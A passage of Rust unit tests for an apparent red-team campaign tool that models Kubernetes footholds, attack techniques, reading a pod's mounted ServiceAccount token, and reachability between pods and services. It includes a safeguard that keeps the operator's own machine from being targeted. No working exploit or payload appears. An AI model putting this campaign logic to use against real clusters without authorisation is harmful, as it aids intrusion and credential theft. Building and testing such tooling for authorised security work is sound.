    let rules = crate::analyzers::default_rules();
    let facts = crate::rules::run_rules_fixpoint(&campaign, &rules, crate::FactsUpdate::default());
    campaign.apply_facts(&facts);

    let cluster_id = EntityId::new("k8s/cluster/cluster-10-96-0-1");
    let pod_id = EntityId::new("ns/?/pod/netshoot");
    let console_id = EntityId::new("ns/?/svc/netshoot-console");

    // The nameless foothold is now the pod it was standing in, and the
    // UnknownSystem is gone.
    assert!(campaign
        .entities
        .find::<UnknownSystem>(&system_id)
        .is_none());
    let pod = campaign
        .entities
        .find::<Pod>(&pod_id)
        .expect("expected the foothold to become a pod");
    assert_eq!(
        pod.meta.name_confidence,
        ran_domain::NameConfidence::Derived
    );
    // Its accumulated runtime data came along with the merge.
    assert!(pod.system.env_vars.contains_key("KUBERNETES_SERVICE_HOST"));

    // Everything hangs off the derived cluster: the pod, the master service's
    // `default` namespace, and the console service whose namespace is unknown.
    let contained = campaign.graph.targets_of(&cluster_id, "contains");
    for expected in [&pod_id, &console_id, &EntityId::new("ns/default")] {
        assert!(
            contained.contains(&expected),
            "expected the cluster to contain {}, it contains {:?}",
            expected.0,
            contained
        );
    }

    // And the reachability edge followed the promotion onto the pod.
    assert!(campaign
        .graph
        .targets_of(&pod_id, "can-reach")
        .contains(&&console_id));
    assert!(campaign
        .graph
        .targets_of(&pod_id, "can-reach")
        .contains(&&EntityId::new("ns/default/svc/kubernetes")));
}

/// Reading a mounted ServiceAccount token resolves both the provisional pod
/// and the namespace-local Services learned from that pod's environment.
#[test]
fn sa_token_places_services_learned_from_a_provisional_pods_env() {
    use ran_domain::{K8sService, UnknownSystem};

    let mut campaign =
        Campaign::bootstrap_with_knowledge("ran", crate::InitialKnowledge::default());
    let system = UnknownSystem::new("10.244.0.9");
    let system_id = system.entity_id();
    campaign.entities.insert_typed(system);

    let env = "KUBERNETES_SERVICE_HOST=10.96.0.1\n\
               KUBERNETES_SERVICE_PORT=443\n\
               NETSHOOT_CONSOLE_SERVICE_HOST=10.103.114.223\n\
               NETSHOOT_CONSOLE_SERVICE_PORT=80\n\
               HOSTNAME=netshoot";
    let env_cmd = sample_exec_ttp(&system_id.0, vec!["sys.envvar"]);
    campaign
        .on_ttp_executed(&env_cmd, &sample_event(env))
        .unwrap();

    let provisional_pod = EntityId::new("ns/?/pod/netshoot");
    let parked_service = EntityId::new("ns/?/svc/netshoot-console");
    assert!(campaign.entities.contains::<Pod>(&provisional_pod));
    assert!(campaign.entities.contains::<K8sService>(&parked_service));

    let jwt = make_test_jwt(
        r#"{
        "kubernetes.io": {
            "namespace": "demo",
            "pod": {"name": "netshoot", "uid": "pod-uid-1"},
            "serviceaccount": {"name": "default", "uid": "sa-uid-1"}
        },
        "sub": "system:serviceaccount:demo:default"
    }"#,
    );
    let mut token_cmd = sample_exec_ttp(&provisional_pod.0, vec!["rawServiceAccountToken"]);
    token_cmd
        .args
        .insert("TARGET_ID".to_string(), provisional_pod.0.clone());
    campaign
        .on_ttp_executed(&token_cmd, &sample_event(&jwt))
        .unwrap();

    let real_pod = EntityId::new("ns/demo/pod/netshoot");
    let placed_service = EntityId::new("ns/demo/svc/netshoot-console");
    assert!(campaign.entities.contains::<Pod>(&real_pod));
    assert!(!campaign.entities.contains::<Pod>(&provisional_pod));
    assert!(campaign.entities.contains::<K8sService>(&placed_service));
    assert!(!campaign.entities.contains::<K8sService>(&parked_service));
    assert!(campaign
        .graph
        .targets_of(&EntityId::new("ns/demo"), "contains")
        .contains(&&placed_service));
    assert!(!campaign
        .graph
        .targets_of(&EntityId::new("k8s/cluster/cluster-10-96-0-1"), "contains")
        .contains(&&placed_service));
    assert!(campaign
        .graph
        .targets_of(&real_pod, "can-reach")
        .contains(&&placed_service));
}

/// The promotion is a belief, not a fact, so it has to stay correctable: when
/// the API server later names the real pod at the same IP, the derived one
/// must fold into it rather than sit beside it as a duplicate.
#[test]
fn an_authoritative_pod_reclaims_the_foothold_promoted_from_env_vars() {
    use ran_domain::{NameConfidence, UnknownSystem};

    let mut campaign =
        Campaign::bootstrap_with_knowledge("ran", crate::InitialKnowledge::default());
    let mut system = UnknownSystem::new("10.244.0.9");
    system.system.ips.push("10.244.0.9".parse().unwrap());
    for (k, v) in [
        ("KUBERNETES_SERVICE_HOST", "10.96.0.1"),
        ("KUBERNETES_SERVICE_PORT", "443"),
        ("HOSTNAME", "netshoot"),
    ] {
        system.system.env_vars.insert(k.to_string(), v.to_string());
    }
    campaign.entities.insert_typed(system);

    let rules = crate::analyzers::default_rules();
    let facts = crate::rules::run_rules_fixpoint(&campaign, &rules, crate::FactsUpdate::default());
    campaign.apply_facts(&facts);

    let derived_id = EntityId::new("ns/?/pod/netshoot");
    assert!(campaign.entities.find::<Pod>(&derived_id).is_some());

    // The API server names the pod: same IP, real namespace.
    let mut real = Pod::new("netshoot", "demo");
    real.meta.name_confidence = NameConfidence::Authoritative;
    real.system.ips.push("10.244.0.9".parse().unwrap());
    let real_id = real.entity_id();
    let mut update = crate::FactsUpdate::default();
    update.new_entities.push(Box::new(real));
    let facts = crate::rules::run_rules_fixpoint(&campaign, &rules, update);
    campaign.apply_facts(&facts);

    assert!(
        campaign.entities.find::<Pod>(&derived_id).is_none(),
        "the derived pod should have folded into the authoritative one"
    );
    let placed = campaign
        .entities
        .find::<Pod>(&real_id)
        .expect("expected the authoritative pod");
    assert!(placed.system.env_vars.contains_key("HOSTNAME"));
}

// ---------------------------------------------------------------------------
// OperatorHost: a system for capability purposes, never a target
// ---------------------------------------------------------------------------
//
// These two properties are independent by design and live in separate code
// paths. The pair of tests below pins both halves, because the failure mode is
// silent: wiring the operator host into target-ness makes ~20 host-oriented
// TTPs applicable to the operator's own machine and nothing errors.

/// A `kind: System` host TTP, the shape of Read Environment Variables or
/// Install Package.
fn system_ttp(id: &str) -> Ttp {
    let mut requires = serde_json::Map::new();
    requires.insert("kind".to_string(), serde_json::json!("System"));
    Ttp {
        status: "enabled".to_string(),
        requires,
        procedures: vec![Procedure::new("shell", "env")],
        ..Ttp::new(id, id, "Discovery")
    }
}

#[test]
fn operator_host_is_a_system_entity_for_capability_lookups() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let host_id = EntityId::new("system/operator-host");

    // The capability half: it is a machine, so it resolves through the same
    // accessor every other system uses and carries a SystemInfo.
    assert!(
        campaign.get_system_entity(&host_id.0).is_some(),
        "operator host must resolve as a system entity"
    );
    assert!(campaign.is_system_entity_id(&host_id));

    // And that SystemInfo is writable through the normal parser path.
    let written = campaign
        .apply_system_update(
            &host_id.0,
            &crate::external_parser::SystemFieldUpdates {
                ips: vec!["10.1.2.3".to_string()],
                ..Default::default()
            },
        )
        .expect("operator host accepts system updates");
    assert!(written > 0);
    let host = campaign
        .entities
        .find::<OperatorHost>(&host_id)
        .expect("operator host exists");
    assert!(host
        .system
        .ips
        .iter()
        .any(|ip| ip.to_string() == "10.1.2.3"));
}

#[test]
fn operator_host_is_not_a_target_of_system_ttps() {
    // The target half, and the regression this whole design exists to prevent:
    // `requires.kind: System` is a wildcard over in-play machines, and the
    // operator's own laptop is not one of them.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("demo", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &pod_id);

    let ttp = system_ttp("read-env");

    let host_tc =
        crate::ttp_applicability::resolve_target_context(&campaign, "system/operator-host")
            .expect("operator host exists");
    assert_eq!(host_tc.target_kind, "OperatorHost");
    assert!(
        !host_tc.is_system,
        "the operator host must never be in play as a system target"
    );
    assert!(
        !crate::ttp_applicability::ttp_applicable_for_target(&ttp, &campaign, &host_tc),
        "a kind: System TTP must not be applicable to the operator's own machine"
    );

    // Same TTP against a real in-play system still applies - the exclusion is
    // targeted, not a blanket narrowing of `kind: System`.
    let pod_tc =
        crate::ttp_applicability::resolve_target_context(&campaign, &pod_id).expect("pod exists");
    assert!(pod_tc.is_system);
    assert!(crate::ttp_applicability::ttp_applicable_for_target(
        &ttp, &campaign, &pod_tc
    ));
}

#[test]
fn startup_probes_land_on_the_operator_host() {
    use ran_domain::BinaryPresence;

    let mut binaries = HashMap::new();
    binaries.insert(
        "kubectl".to_string(),
        BinaryPresence::Present("/usr/local/bin/kubectl".to_string()),
    );
    binaries.insert("socat".to_string(), BinaryPresence::Absent);

    let campaign = Campaign::bootstrap_with_knowledge(
        "Ran",
        crate::InitialKnowledge {
            operator_host_name: Some("op-laptop".to_string()),
            operator_host_binaries: binaries,
            operator_host_ips: vec!["192.168.1.23".parse().unwrap()],
            ..Default::default()
        },
    );

    let host = campaign
        .entities
        .find::<OperatorHost>(&EntityId::new("system/operator-host"))
        .expect("operator host exists");
    assert_eq!(host.name, "op-laptop");
    assert_eq!(
        host.system.has_binary("kubectl"),
        BinaryPresence::Present("/usr/local/bin/kubectl".to_string())
    );
    // A probed-and-missing tool is recorded as Absent, which is distinct from
    // Unknown ("never looked") for readiness scoring.
    assert_eq!(host.system.has_binary("socat"), BinaryPresence::Absent);
    assert_eq!(host.system.has_binary("labctl"), BinaryPresence::Unknown);
    assert_eq!(host.system.ips.len(), 1);
}
